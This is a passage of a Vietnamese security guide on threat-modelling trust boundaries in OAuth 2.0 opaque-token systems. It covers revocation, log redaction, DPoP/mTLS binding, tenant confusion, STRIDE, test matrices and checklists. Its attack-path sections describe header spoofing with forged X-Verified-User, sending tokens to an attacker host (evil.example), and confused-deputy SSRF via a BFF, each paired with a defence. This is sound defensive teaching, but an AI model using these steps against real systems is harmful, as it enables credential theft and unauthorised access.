- Xác thực danh tính service phát event và quyền trong issuer/tenant.
- Bảo vệ integrity trên đường truyền hoặc qua chữ ký, tùy hạ tầng.
- Xác minh version/idempotency; bỏ event cũ.
- Không cho một service ít quyền revoke token của mọi tenant.
- Giới hạn blast radius và audit thao tác.
- Không gửi raw access token vào message bus nếu không cần thiết.
- Có chính sách khi event delivery chậm/mất.

### 13.2. Revoke không phải chỉ xóa một cache key

**RFC 7009** định nghĩa giao diện client gửi yêu cầu thu hồi token tới AS. Một HTTP 200 có thể được trả cả khi token không tồn tại/đã vô hiệu. Nó **không chứng minh** mọi RS đã nhận revoke, và không bảo đảm AS tự thu hồi mọi access token liên quan tới một refresh token theo cách giống nhau.

Để xây dựng threat model, phải biết:

- Revoke token đơn lẻ hay cả grant/refresh-token family?
- Tác động cascade tới token liên quan của AS cụ thể ra sao?
- Cache RS/gateway được cập nhật thế nào?
- Thao tác revoke có idempotent không, và lỗi mạng được retry như thế nào?
- **Revoke-to-deny latency** tối đa đã chấp nhận là bao nhiêu?

### 13.3. Không tạo “quyền phủ quyết” cho dữ liệu chưa xác thực

Một endpoint như:

```http
POST /security/revoke HTTP/1.1
Content-Type: application/json

{"tokenId":"target-token","reason":"suspicious"}
```

không được cho public client tùy ý thu hồi token người khác nếu không có authentication, authorization, tenant scoping và chống lạm dụng. **Tín hiệu rủi ro** không phải **quyền điều khiển trạng thái bảo mật**.

## 14. TB-10: Dữ liệu nhạy cảm → logs, metrics và công cụ vận hành

Token có thể đi qua rất nhiều thành phần phụ trợ:

```text
Client -> Gateway -> BFF -> RS -> AS
           |        |      |
           v        v      v
         Logs      APM    Error tracker
```

Một Bearer token được log vào hệ thống observability có thể trở thành **credential bị lộ**, ngay cả khi tất cả network hop chính đều dùng TLS.

### 14.1. Tránh các trường gây rò rỉ

Không ghi:

- Header `Authorization` có raw token.
- Refresh token, client secret, private key hoặc session cookie.
- Query URL chứa `access_token`.
- DPoP proof JWT đầy đủ, certificate private key.
- Introspection request/response đầy đủ nếu có dữ liệu nhạy cảm không cần thiết.
- Token trong exception string, traceback, crash report hoặc analytics.

Có thể ghi:

- Request/trace ID, issuer và client ID đã được verify theo policy.
- Kết quả `active/inactive` và mã phân loại lỗi.
- Endpoint/route, status, latency và cache hit/miss.
- Token fingerprint **HMAC dẫn xuất có khóa nội bộ**, không phải raw token.
- Operation ID revocation, event version và revoke-to-deny timing.
- Tenant/subject identifier ở mức cần thiết, có phân quyền và thời gian lưu phù hợp.

### 14.2. Data minimization là trust-boundary control

Không chuyển mọi metadata introspection sang frontend hoặc log chỉ vì AS đã trả. Mỗi downstream component chỉ nên nhận **thông tin tối thiểu cần cho chức năng**. Nếu BFF cần biết “được xem đơn hàng hay không”, nó không nhất thiết cần log toàn bộ `sub`, `scope`, `aud` và trạng thái của mọi token.

## 15. Sender-constrained token tạo thêm một trust boundary

Một opaque access token vẫn có thể bị ràng buộc vào khóa/chứng chỉ để giảm nguy cơ replay chỉ bằng chuỗi token.

### 15.1. DPoP theo RFC 9449

Client trình token cùng DPoP proof JWT. Một token DPoP-bound có thể được AS mô tả qua metadata:

```json
{
  "active": true,
  "token_type": "DPoP",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "cnf": {
    "jkt": "BASE64URL_JWK_THUMBPRINT"
  }
}
```

RS phải:

1. Verify DPoP proof signature bằng public JWK của proof và algorithm allowlist.
2. So JWK thumbprint theo **RFC 7638** với `cnf.jkt` từ token metadata tin cậy.
3. Kiểm tra `htm`, `htu`, `iat`, `jti` và `ath` của access token.
4. Kiểm tra nonce nếu server yêu cầu và chống replay proof theo policy.
5. Vẫn kiểm tra `active`, audience, scope và quyền tài nguyên.

**Một proof ký đúng bởi khóa bất kỳ chưa đủ**: khóa phải đúng khóa **token được AS bind**. Nếu sender constraint được yêu cầu, không fallback token sang Bearer khi thiếu proof.

### 15.2. mTLS certificate-bound token theo RFC 8705

Introspection có thể có:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "cnf": {
    "x5t#S256": "BASE64URL_SHA256_DER_CLIENT_CERTIFICATE"
  }
}
```

RS hoặc gateway có thẩm quyền phải xác minh **client certificate thực đã được TLS handshake xác thực**, tính SHA-256 thumbprint của DER leaf certificate và so với `cnf["x5t#S256"]`. Chứng chỉ được một CA tin cậy cấp nhưng **khác thumbprint** vẫn không khớp token binding.

### 15.3. Gateway terminate TLS: chứng chỉ nào được tin?

```text
Client C1 --mTLS--> Gateway G1 --mTLS--> Orders backend
```

Backend có thể thấy **certificate G1** ở kết nối nội bộ, không phải certificate C1 của client. Nếu backend cần kiểm tra `cnf` của token bind C1, phải nhận **verified client-certificate context** từ gateway qua trust boundary được bảo vệ, hoặc giao trách nhiệm kiểm tra binding cho gateway và chỉ tin quyết định qua kênh đáng tin.

Không tin `X-Client-Cert`/`X-mTLS-Verified` do client tự khai.

### 15.4. Sender constraint không xóa mọi rủi ro

Nếu attacker lấy cả token **và private key**, binding không còn chặn replay của attacker. XSS trong browser có thể sử dụng key non-extractable thông qua runtime nếu chiếm quyền thực thi. Cần tiếp tục chống XSS, bảo vệ keys, thu hồi token, rotate credential và phân quyền object.

## 16. Multi-issuer và multi-tenant: hai nguồn nhầm lẫn nguy hiểm

Một RS có thể được phép nhận token từ nhiều AS:

```text
Issuer A: https://auth-a.example
Issuer B: https://auth-b.example

Resource:
  Orders API
```

### 16.1. Issuer confusion

Nếu hệ thống chỉ tìm token trong một cache chung dựa trên prefix hoặc identifier do client nhập, metadata có thể bị dùng sai issuer context.

Điều cần đảm bảo:

- Danh sách issuer được **đăng ký** và ràng buộc trust configuration.
- Introspection endpoint/caller credential được chọn bằng cấu hình tin cậy.
- Metadata được namespace theo issuer/caller, không trộn cache của AS-A và AS-B.
- `sub` của hai issuer **không tự đồng nghĩa cùng một người**.
- Không gửi raw token của issuer A cho endpoint không liên quan của issuer B.
- Không sử dụng một issuer không tin cậy chỉ vì client tự gửi `iss` header.

### 16.2. Tenant confusion

Nếu hệ thống có `tenant-a` và `tenant-b`:

- Tenant ID trong URL phải được kiểm tra với **principal và quyền đang có**, không tin trực tiếp.
- Cache authorization cần tách subject, tenant, action và resource.
- Admin của tenant A không mặc định là admin của tenant B.
- Một service account có scope rộng vẫn cần policy truy cập dữ liệu/tenant.
- Nếu AS phát hành multi-tenant token, contract về tenant/organization phải rõ: token mô tả **ngữ cảnh nào**, RS xác minh ra sao và khi nào phải chọn tenant mới.

### 16.3. Exact match quan trọng hơn “trông giống”

Sai:

```text
if audience.startsWith("https://api.orders.example"):
    allow()
```

Một audience có thể chứa tên nhìn tương tự nhưng khác Resource Server thực. Định danh audience phải được so theo **hợp đồng chính xác**, không prefix hay substring.

## 17. Biên giới thời gian: expiration, revocation và request đang chạy

Trong threat model cần tính cả **thời gian**. Một token có thể hợp lệ ở `T0` và không hợp lệ ở `T1`.

| Mốc | Trạng thái hoặc sự kiện | Điều RS cần cân nhắc |
| --- | --- | --- |
| `T0` | AS phát token | Client nhận `expires_in` và quyền theo grant |
| `T1` | RS introspect token | Có bằng chứng `active` ở thời điểm này |
| `T2` | AS revoke token | Trạng thái có thẩm quyền thay đổi |
| `T3` | RS đọc cached `active: true` | Có thể stale so với AS |
| `T4` | Cache hết TTL hoặc invalidation | RS phải xác minh/deny theo state mới |
| `T5` | Token đạt `exp` | Không chấp nhận token quá hạn theo policy |

### 17.1. Expiring khác expired

Client có thể refresh sớm theo `expires_in` hoặc deadline nội bộ để giảm 401. Nhưng RS không được tin thời hạn do client tự khai. Với opaque token, `exp` trong introspection là optional theo RFC 7662; nếu có, dùng đúng **Unix seconds** và giới hạn cache không vượt expiration.

### 17.2. Một request được cấp quyền rồi thì sao?

Nếu token bị revoke trong khi một request rất dài đang xử lý, OAuth không có quy tắc chung bắt mọi nghiệp vụ tự động rollback. Cần định nghĩa **điểm kiểm tra quyền** (bắt đầu request, trước commit, trước khi phát hành dữ liệu nhạy cảm, khi khởi động background job) theo risk và tính chất nghiệp vụ.

Một access token được verify khi bắt đầu request không phải giấy phép vĩnh viễn cho mọi tác vụ bất đồng bộ sinh ra sau đó.

## 18. STRIDE: đặt câu hỏi trên từng trust boundary

**STRIDE** là cách phân nhóm threats: **Spoofing, Tampering, Repudiation, Information Disclosure, Denial of Service, Elevation of Privilege**. Không cần bắt mọi lỗi vào duy nhất một nhóm; mục tiêu là không bỏ sót kiểu tấn công quan trọng.

| STRIDE | Boundary ví dụ | Tình huống | Kiểm soát chủ đạo |
| --- | --- | --- | --- |
| **S — Spoofing** | Gateway → RS | Attacker tự gửi `X-Verified-User: admin` | Authenticated gateway identity, strip headers, no bypass |
| **S — Spoofing** | RS → AS | Introspection endpoint bị đổi sang host giả | Pinned AS configuration, TLS hostname verification |
| **T — Tampering** | AS → RS | `active`/`scope` bị sửa trên đường | Protected channel, response validation; signed profile nếu triển khai |
| **T — Tampering** | Control plane → cache | Event revoke cũ xóa deny mới | Authenticated/versioned events, tombstone precedence |
| **R — Repudiation** | Revoke admin action | Không xác định ai thu hồi token | Operation ID, authorization audit, immutable metadata |
| **I — Disclosure** | Gateway → logs | Raw Bearer token bị log | Redaction, data minimization, access control |
| **I — Disclosure** | Browser → BFF/SPA | XSS trích xuất token trong storage | BFF, CSP, input sanitization, token lifecycle |
| **D — DoS** | RS → introspection | Token ngẫu nhiên gây AS query storm | Rate limit, timeout, bounded cache, AS capacity |
| **D — DoS** | Security action API | Attacker giả tín hiệu revoke token khác | Strong auth/RBAC, rate limit, severity thresholds |
| **E — Privilege** | Metadata → Orders DB | Token `orders.read` đọc đơn tenant khác | Object-level authorization, tenant-aware policy |
| **E — Privilege** | BFF → downstream API | BFF bị lừa chuyển token sang đích khác | Destination allowlist, audience check, SSRF protection |
| **E — Privilege** | JWT verifier | RS tin key/issuer/alg sai | Issuer-bound JWKS, alg allowlist, signature + claims validation |

### 18.1. Đừng chỉ viết “dùng TLS” cho mọi rủi ro

TLS giúp bảo vệ kênh giữa hai endpoint **đúng danh tính**. Nó **không** ngăn:

- Client gửi dữ liệu/headers giả qua một kết nối TLS hợp lệ.
- XSS gửi request với quyền phiên.
- Gateway backend bị bypass bởi đường mạng khác.
- AS trả metadata active cho token **sai audience**.
- Một cache active trở nên stale sau revoke.
- User hợp lệ đọc dữ liệu của tenant khác do BOLA.
- BFF có quyền rộng bị lừa gọi URL attacker chỉ định.

Mỗi risk phải gắn với **cơ chế riêng, owner, cách kiểm thử**.

## 19. Ví dụ attack path: forged verified-identity header

Giả sử kiến trúc:

```text
Internet -> Gateway (introspects token) -> Orders backend
```

Backend tin `X-Verified-User`, `X-Scopes` từ gateway. Một endpoint backend vô tình được publish trực tiếp.

### Chuỗi tấn công

1. Attacker tìm thấy địa chỉ backend trực tiếp.
2. Attacker gửi request tới backend, không qua gateway.
3. Attacker thêm `X-Verified-User=admin` và `X-Scopes=orders.read`.
4. Backend tin header do không xác thực danh tính gateway.
5. Backend load đơn hàng và bỏ kiểm tra principal thật.

**Điểm trust boundary bị vượt sai:** dữ liệu không đáng tin từ Internet được **nâng thành verified identity** ở backend.

### Chặn đường tấn công

- Đóng đường network bypass hoặc yêu cầu backend xác thực gateway service identity.
- Gateway xóa/ghi đè header danh tính từ client.
- Backend chỉ chấp nhận signed/authenticated context từ nguồn đã đăng ký.
- Backend tự introspect token nếu cần mô hình zero-trust ở từng service.
- Object authorization vẫn bắt buộc.

### Test chấp nhận

```text
Given: direct network path to Orders backend is attempted
And: request contains forged X-Verified-User and X-Scopes
When: backend handles the request
Then: request is rejected or cannot reach backend
And: no order data is returned
```

Một test chỉ gọi qua gateway và xác nhận token hợp lệ hoạt động **không phát hiện được** lỗi bypass này.

## 20. Ví dụ attack path: introspection được gửi tới AS giả

Giả sử RS cho client cung cấp tên introspection endpoint, hoặc service tự suy URL từ prefix của token.

### Chuỗi tấn công

```text
Attacker gửi opaque token T + issuerUrl=https://evil.example/introspect
     |
     v
RS POST token=T tới evil.example
     |
     v
Attacker thu được raw Bearer token T
     |
     +-- Có thể replay T nếu nó còn hợp lệ và chưa sender-constrained
```

**Boundary bị vượt sai:** RS dùng **untrusted client input** làm nguồn xác định **authority** để gửi credential.

### Biện pháp

- AS endpoint được **pin/configure** theo issuer đã đăng ký.
- Không làm network fetch tới URL do token/request header khai.
- Áp egress allowlist và chống SSRF/redirect sai đích.
- Không forward Authorization header của RS theo redirect đến host khác.
- Giới hạn token acceptance theo issuer/resource contract.
- Theo dõi mọi kết nối introspection đến host chưa biết.

### Test chấp nhận

```text
Given: client sends arbitrary issuer or introspection URL
When: RS validates opaque token
Then: no outbound request reaches attacker-controlled URL
And: opaque token is never forwarded there
```

## 21. Ví dụ attack path: cache cũ ghi đè revocation

AS đã revoke token T, gửi event tới RS. Một response introspection cũ còn ở trên mạng đến sau event.

### Điều gì sai?

```text
T0 RS introspects T, AS reads active=true
T1 AS commits revoke(T)
T2 RS receives revoke event, marks DENY
T3 Older introspection response active=true arrives
T4 Cache setter overwrites DENY with ALLOW  // CRITICAL BUG
```

**Boundary bị vượt sai:** chứng cứ **cũ hơn** thay thế trạng thái có thẩm quyền **mới hơn**.

### Biện pháp

- Deny overlay/tombstone ưu tiên `active: true` cũ.
- Event có version/sequence khi có hạ tầng hỗ trợ; consumer idempotent.
- Introspection cache và revocation store được điều phối.
- TTL hữu hạn không vượt `exp`.
- Test reorder/delay giữa introspection và revoke ở mọi replica.

**Không được giả định event broker luôn giao theo thứ tự tuyệt đối trên mọi partition/region**. Threat model phải ghi rõ những giả định consistency thực tế.

## 22. Ví dụ attack path: confused deputy ở nhiều audience

Một user hợp lệ có token:

```json
{
  "active": true,
  "aud": "https://api.orders.example",
  "scope": "orders.read"
}
```

Frontend yêu cầu BFF:

```http
POST /bff/fetch HTTP/1.1
Content-Type: application/json

{"url":"https://api.billing.example/admin/invoices"}
```

Nếu BFF:

1. Nhận URL bất kỳ.
2. Gắn access token Orders.
3. Gửi request tới Billing.
4. Billing không kiểm tra audience hoặc có trust bypass.

thì BFF đã trở thành một **confused deputy** có quyền gửi credential và tạo request vượt dự định.

Cần chặn **ở hai phía**: BFF có destination allowlist/token selection đúng audience; Billing luôn kiểm tra token audience và scope. **Một boundary an toàn không nên phụ thuộc vào việc thành phần khác luôn hoàn hảo**.

## 23. Ví dụ thiết kế an toàn: Orders API kiểm tra opaque token

```mermaid
sequenceDiagram
    autonumber
    participant C as Browser/BFF/Client
    participant G as API Gateway
    participant R as Orders RS
    participant A as Authorization Server
    participant D as Orders DB
    C->>G: Bearer opaque token T hoặc session đã chuyển đổi hợp lệ
    G->>R: Authenticated request/token/context
    R->>A: POST /introspect(T), RS caller authentication
    A-->>R: active, aud, scope, exp, cnf nếu có
    R->>R: Validate exact metadata và sender proof nếu cần
    R->>D: Lookup order theo principal/tenant policy
    D-->>R: Order + ownership/ACL
    R->>R: Authorize action trên object
    R-->>G: 200/401/403/404/503
    G-->>C: Response đã lọc
```

Sơ đồ đơn giản hóa để nhấn boundary; RS có thể dùng cache introspection còn hạn hoặc giao một phần validation cho gateway theo trust contract được xác thực. **Không xem việc AS đã cấp token là bằng chứng user được phép xem object**.

### 23.1. Pseudocode RS authorization

```text
function authorizeOrdersRequest(request, route):
    token = parseExactlyOneBearerToken(request)

    if token is missing or malformed:
        return 401

    if authoritativeLocalDenySet.contains(safeFingerprint(token)):
        return 401

    metadata = trustedIntrospectionOrUnexpiredCache(
        token = token,
        issuer = route.configuredIssuer,
        callerContext = route.configuredResourceIdentity
    )

    if metadata unavailable due to dependency error:
        return 503

    if metadata.active is not exactly boolean true:
        return 401

    if !audienceMatchesExactly(metadata.aud, route.expectedAudience):
        return 401

    if !scopeSetContains(metadata.scope, route.requiredScope):
        return 403

    if !tokenTimeAndSenderBindingValid(metadata, request, route):
        return 401

    if authoritativeLocalDenySet.contains(safeFingerprint(token)):
        return 401

    principal = verifiedPrincipal(metadata)
    resource = ordersRepository.findById(request.orderId)

    if resource missing:
        return 404

    if !orderPolicy.canAct(
        principal,
        resource,
        action = route.requiredAction,
        tenant = principal.tenant
    ):
        return 403 or 404 according to concealment policy

    return allowWithPrincipalAndResource(principal, resource)
```

Đây là **pseudocode khái niệm**, không thay thế thư viện OAuth/introspection được kiểm thử. Những điều cần triển khai thêm:

- Size/timeouts cho input, introspection JSON và network.
- CORS/CSRF/headers tùy route.
- Cache state consistency theo mục tiêu revocation.
- Multi-issuer routing từ **cấu hình đáng tin**, không từ token.
- Replay protection cho DPoP proof nếu dùng.
- Idempotency cho thao tác nghiệp vụ có side effect.
- Không log raw Bearer token.
- Correct HTTP error mapping theo RFC 6750 và API contract.

### 23.2. Policy mẫu

```yaml
# Cấu hình minh họa; không phải schema tiêu chuẩn.
issuers:
  primary:
    issuer: https://auth.example
    introspection_url: https://auth.example/oauth2/introspect
    caller_identity_ref: vault://prod/orders/introspection-client

resources:
  orders:
    expected_audience: https://api.orders.example
    routes:
      GET /v1/orders/{id}:
        required_scope: orders.read
        object_policy: order.read
        require_sender_constraint: false
      POST /v1/orders:
        required_scope: orders.write
        object_policy: order.create
        require_sender_constraint: true

introspection_cache:
  max_positive_ttl_seconds: 15
  never_exceed_token_exp: true
  fail_closed_when_no_valid_metadata: true
  revoke_event_invalidation: true

gateway:
  backend_identity_required: true
  strip_untrusted_identity_headers: true
  disallow_direct_backend_access: true
```

Các con số như **15 giây** là minh họa. Chúng phải được điều chỉnh theo **SLO revoke-to-deny, rủi ro dữ liệu, năng lực AS và kiến trúc thật**.

## 24. Cách ưu tiên rủi ro trong threat model

Không nên chỉ xếp hạng theo “lỗ hổng nào nghe đáng sợ”. Một risk register cần ghi **điều kiện tấn công**, **tác động**, **khả năng**, **controls hiện có** và **bằng chứng kiểm thử**.

| Risk ID | Mô tả | Tác động có thể | Ưu tiên minh họa |
| --- | --- | --- | --- |
| R-01 | Gateway bypass + trust identity headers | Chiếm quyền truy cập nhiều API | Rất cao |
| R-02 | RS gửi token tới introspection URL do client chọn | Lộ Bearer credential và SSRF | Rất cao |
| R-03 | RS chỉ kiểm tra `active`, không kiểm tra audience | Token dùng chéo Resource Server | Rất cao |
| R-04 | BOLA/tenant isolation thiếu | Đọc/sửa dữ liệu tenant khác | Rất cao |
| R-05 | Cache `active` lâu hơn revoke SLO | Token bị thu hồi vẫn dùng được | Cao tùy dữ liệu |
| R-06 | AS timeout thì RS fail open | Token không được verify vẫn được cho qua | Rất cao |
| R-07 | Raw token trong telemetry | Credential leakage và replay | Cao |
| R-08 | DPoP proof không verify `ath`/`jkt` | Bypass sender constraint | Cao |
| R-09 | Multi-issuer cache không tách namespace | Identity/authority confusion | Cao |
| R-10 | Chỉ dựa IP khác để tự revoke toàn user | False-positive DoS | Trung bình/cao tùy quy mô |

**Mức ưu tiên ở bảng là giả định giáo dục**, không phải đánh giá thực tế cho một công ty cụ thể. Khi có dữ liệu, dùng thang impact/likelihood, số người dùng, mức nhạy cảm, exposure, khả năng khai thác và detection/recovery để quyết định.

### 24.1. Gắn owner và bằng chứng

Một risk record có thể gồm:

```yaml
risk_id: R-03
boundary: AS introspection metadata -> Orders authorization
threat: Cross-audience token acceptance
asset: Orders API and tenant data
attack_precondition: Attacker has a valid token for a different resource
expected_invariant: "Orders accepts only exact audience https://api.orders.example"
control_owner: Orders backend team
controls:
  - exact_audience_validation
  - negative_authorization_tests
validation:
  - token_for_billing_must_be_rejected_by_orders
status: open_for_assessment
```

Mẫu này dùng để **tư duy threat model**, không tạo file risk record hay thay đổi metadata bài học khác.

## 25. Test matrix theo từng trust boundary

| ID | Ranh giới / Test case | Kết quả mong đợi |
| --- | --- | --- |
| TB-01 | Browser tự gửi `X-User-Id: admin` | Backend không tin header tự khai |
| TB-01 | SPA bundle chứa client secret | Security review chặn hardcode secret |
| TB-01 | XSS cố đọc HttpOnly BFF session cookie | JS không đọc trực tiếp cookie; XSS use-session threat vẫn được xét |
| TB-01 | POST qua session cookie thiếu CSRF proof theo policy | Từ chối |
| TB-01 | Authorization callback `state` sai | Từ chối OAuth response |
| TB-02 | API request thiếu token trên protected route | 401 |
| TB-02 | Request có token ở URL thay cho header | API không mặc định chấp nhận kênh rò rỉ |
| TB-02 | CORS origin hợp lệ nhưng token sai audience | RS vẫn từ chối |
| TB-02 | Gateway rate limit bị vượt | Chặn theo policy, không cho bypass backend |
| TB-03 | Direct backend access vượt gateway | Không thể truy cập hoặc bị authentication chặn |
| TB-03 | Client gửi `X-Verified-User` giả qua gateway | Gateway strip/overwrite, backend không tin giả |
| TB-03 | Gateway→backend channel không xác thực | Không cho tin identity context |
| TB-03 | Backend nhận forwarded headers từ client không tin | Không dùng để tạo trusted external URI |
| TB-04 | BFF proxy nhận URL attacker chỉ định | Không gửi token tới URL ngoài allowlist |
| TB-04 | BFF chuyển Orders token tới Billing | BFF/RS từ chối vì sai audience |
| TB-04 | Backend theo HTTP redirect khác host với Authorization header | Không rò token sang đích ngoài policy |
| TB-05 | Introspection URL do client tự cung cấp | RS không gửi token tới URL đó |
| TB-05 | AS certificate/hostname không hợp lệ | RS từ chối, không bỏ TLS validation |
| TB-05 | Caller introspection credential sai | Không cấp quyền; báo lỗi dependency |
| TB-05 | RS bị compromise và xin introspect token client khác | Least-privilege caller policy hạn chế |
| TB-06 | HTTP 200 + `active: false` | RS từ chối |
| TB-06 | HTTP 200 + `active: "true"` | RS từ chối sai kiểu |
| TB-06 | Response thiếu `active` | RS từ chối |
| TB-06 | Token có `aud` Billing gửi Orders | RS từ chối |
| TB-06 | Token có scope `orders.readall` nhưng route đòi `orders.read` | Exact scope matching, từ chối |
| TB-06 | Response metadata thiếu trường policy bắt buộc | RS từ chối |
| TB-06 | HTTP 5xx/timeout AS, không có cache hợp lệ | RS fail closed; lỗi dependency |
| TB-06 | Signed introspection response chữ ký sai | Không dùng metadata |
| TB-06 | Signed response đúng signature nhưng token `active: false` | RS từ chối |
| TB-07 | Token hợp lệ nhưng user đổi `orderId` sang owner khác | 403/404 theo policy |
| TB-07 | Admin tenant A đọc dữ liệu tenant B | Không được phép nếu không có quyền chéo |
| TB-07 | User nhập `tenantId` trong body rồi API dùng làm auth | Test phát hiện và từ chối |
| TB-07 | Cache object permission thiếu tenant | Không rò/chia sẻ quyền chéo tenant |
| TB-08 | Token expired nhưng positive cache còn hạn | Cache không vượt `exp` |
| TB-08 | Token vừa revoked, cache chưa invalidated | Đo revoke-to-deny so SLO |
| TB-08 | Introspection active cũ đến sau revoke event | Deny mới thắng |
| TB-08 | Cache context của issuer A dùng cho issuer B | Không chấp nhận |
| TB-08 | Một region cache stale khi region khác đã deny | Phát hiện propagation gap |
| TB-09 | Revoke event từ nguồn không xác thực | RS/AS bỏ event |
| TB-09 | Event cũ đến sau event mới | Không hồi sinh token |
| TB-09 | User ít quyền gọi admin revoke endpoint | Bị từ chối |
| TB-09 | RFC 7009 trả HTTP 200 | Không tự coi mọi RS đã deny |
| TB-10 | Gateway log full Authorization header | Security test phát hiện và chặn |
| TB-10 | Trace chứa refresh token/client secret | Redaction, không xuất credential |
| Sender | DPoP token thiếu proof, fallback Bearer | Bị từ chối |
| Sender | DPoP `jkt` không khớp khóa proof | Bị từ chối |
| Sender | DPoP `ath` sai, `htu` hoặc `htm` sai | Bị từ chối |
| Sender | DPoP `jti` bị replay qua hai replicas | Chặn theo anti-replay policy |
| Sender | mTLS token bind cert C1 nhưng request dùng C2 | Từ chối dù cert C2 có CA tin cậy |
| Sender | Proxy chuyển cert của gateway thay cert client | Test phát hiện sai trust context |
| Lifecycle | Refresh token bị reuse do hai BFF replicas | Detection/coordinator xử lý theo policy |
| Lifecycle | Logout chỉ xóa cookie browser, server session còn active | Test phát hiện lỗi |
| Lifecycle | Token active nhưng grant/session bị revoke theo policy | RS/AS từ chối theo cập nhật trạng thái |
| Resilience | AS outage + cache expired | RS không fail open |
| Resilience | Lưu token tạm trong exception/log khi AS timeout | Không log credential |

Để test có ý nghĩa, phải **tạo request qua những đường attacker có thể truy cập**, kể cả đường backend trực tiếp, route phụ, proxy khác vùng và cache được làm stale có chủ đích. Chỉ kiểm thử happy path “token hợp lệ trả 200” không thể chứng minh các trust boundaries an toàn.

## 26. Tabletop exercise: kiểm tra một hệ thống mới trước production

Giả sử nhóm chuẩn bị triển khai dashboard dùng BFF, gateway và Orders RS. Hãy trả lời lần lượt:

**Câu hỏi 1 — Token ở đâu?** Browser có thể đọc access token không? Nếu không, BFF dùng cookie session gì, session store đặt đâu, và XSS/CSRF được xử lý thế nào?

**Câu hỏi 2 — Ai xác thực token?** Gateway introspect rồi chuyển verified context, hay Orders tự introspect? Có đường mạng nào bỏ qua bước đó không?

**Câu hỏi 3 — Ai quyết định AS?** Introspection endpoint lấy từ trusted config hay client có thể ảnh hưởng? Nếu hệ thống đa issuer, token A có bị gửi nhầm tới AS-B không?

**Câu hỏi 4 — Metadata nào bắt buộc?** Nếu introspection có `active: true` nhưng không có `aud`, Orders làm gì? Nếu có scope nhưng thiếu owner/tenant policy, API có cho truy cập không?

**Câu hỏi 5 — Token bị revoke có hiệu lực sau bao lâu?** Cache active tồn tại tối đa bao lâu? Có push invalidation không? Replica dự phòng khi mất kết nối làm gì?

**Câu hỏi 6 — Ai có quyền revoke?** Security service dùng credential/role gì? Một tenant có thể gây revoke tenant khác hay không?

**Câu hỏi 7 — Proof ai kiểm tra?** Với DPoP/mTLS, gateway hay backend verify? Nếu TLS terminate ở edge, backend lấy verified client certificate từ đâu?

**Câu hỏi 8 — Bí mật rò ở đâu?** Proxy access logs, APM, error tracker và queue có redaction token/RT/client secret chưa?

**Câu hỏi 9 — Đổi quyền tài nguyên có được phản ánh?** Nếu user mất quyền đọc một đơn, RS có chặn dù token vẫn active? Có authorization cache stale nào cần invalidate?

**Câu hỏi 10 — Bằng chứng là gì?** Có test tái hiện forged header, wrong audience, BOLA, AS outage, stale cache và token leak không? Ai là owner của mỗi control?

Đầu ra mong muốn là **sơ đồ DFD cập nhật, trust boundary inventory, danh mục rủi ro có owner và một tập negative tests**. Bài này không yêu cầu tạo các artifact đó ngoài Markdown được giao.

## 27. Checklist hoàn chỉnh khi review trust boundaries

1. **Vẽ DFD và đánh dấu từng ranh giới**: browser, BFF, gateway, RS, AS, cache, data store, control plane và observability.
2. **Kiểm kê credential và authority**: raw access/refresh token, session cookie, introspection credential, key/cert và revocation permission.
3. **Xác định ai có thể gửi dữ liệu qua mỗi boundary**, kể cả attacker có tài khoản quyền thấp, service bị compromise và đường bypass.
4. **Không tin headers do client tự khai**; gateway→backend phải xác thực nguồn và integrity.
5. **Cố định AS/introspection endpoint** theo trusted configuration, không URL từ token/request.
6. **Xác thực RS khi introspect**, dùng TLS, quyền tối thiểu và quản lý secret rotation.
7. **Parse response đúng**: `active` boolean, metadata theo contract, lỗi AS khác inactive.
8. **Kiểm tra audience/resource chính xác**, scope thành tập quyền nguyên vẹn và token profile.
9. **Kiểm tra quyền object/tenant** sau khi token validation đạt; chống BOLA và cache authorization sai ngữ cảnh.
10. **Ngăn BFF open proxy/SSRF**: destination allowlist, không tự chuyển token qua redirect/host tùy ý.
11. **Phân biệt CORS với authentication**, và có CSRF protection cho cookie-based state-changing operations.
12. **Phân biệt opaque với JWT**: opaque thường introspect; JWT cần chữ ký/claims, không chỉ decode payload.
13. **Sender constraint nếu có phải được verify tại request**: DPoP `cnf.jkt`/proof hoặc mTLS `cnf["x5t#S256"]`/cert.
14. **Không downgrade** token sender-constrained sang Bearer khi thiếu proof.
15. **Cache có TTL hữu hạn**, không vượt `exp`, gắn issuer/caller context và tính đến revoke-to-deny SLO.
16. **Authoritative deny thắng stale allow**, xử lý event trùng/đảo thứ tự và multi-region.
17. **Fail closed khi thiếu chứng cứ**: AS timeout, cache hết hạn, sai metadata, proxy mất trusted identity.
18. **Control plane có xác thực và RBAC**, idempotent revoke, audit và giới hạn blast radius.
19. **Không log raw credential**, redaction trên gateway, BFF, RS, AS, queues và error trackers.
20. **Định nghĩa incident/rollback**: token compromise, client secret leak, session takeover, replay và AS outage.
21. **Gắn owner, risk và negative test** cho mỗi boundary; test qua các đường thực tế có thể bypass.
22. **Review lại khi kiến trúc đổi**: thêm AS/RS/region, đổi proxy, thay token profile, cache, grant hoặc key rotation.

**Kết luận:** Trong hệ thống **OAuth 2.0 opaque access token**, biên giới tin cậy xuất hiện ở mọi nơi **một credential, metadata hoặc quyết định về quyền** chuyển sang thành phần khác. Introspection giúp RS hỏi AS về trạng thái token, nhưng **không tự biến browser thành trusted client, không bảo vệ chống spoofing header, không thay audience/scope/object authorization và không loại bỏ cache stale**. Một threat model hữu ích phải xác định **đúng người phát biểu, nguồn bằng chứng, thời điểm và phạm vi** của mỗi quyết định; sau đó kiểm chứng các ranh giới bằng negative tests, khả năng chịu lỗi, thu hồi có hiệu lực và vận hành có audit.

### Tài liệu chuẩn tham khảo

- **RFC 6749 — The OAuth 2.0 Authorization Framework:** vai trò client/AS/RS, access/refresh token, grant và scope.
- **RFC 6750 — OAuth 2.0 Bearer Token Usage:** cách trình Bearer token và HTTP auth errors.
- **RFC 7009 — OAuth 2.0 Token Revocation:** endpoint thu hồi token và semantics của HTTP 200.
- **RFC 7662 — OAuth 2.0 Token Introspection:** `active`, metadata, phân quyền introspection caller và protected resources.
- **RFC 7636 — Proof Key for Code Exchange (PKCE):** bảo vệ authorization code exchange.
- **RFC 8707 — Resource Indicators for OAuth 2.0:** resource/audience phù hợp với API đích.
- **RFC 8693 — OAuth 2.0 Token Exchange:** cấp token mới cho delegation/audience được kiểm soát.
- **RFC 8705 — OAuth 2.0 Mutual-TLS Client Authentication and Certificate-Bound Access Tokens:** mTLS sender-constraining.
- **RFC 9449 — OAuth 2.0 Demonstrating Proof of Possession (DPoP):** proof, key binding và chống replay.
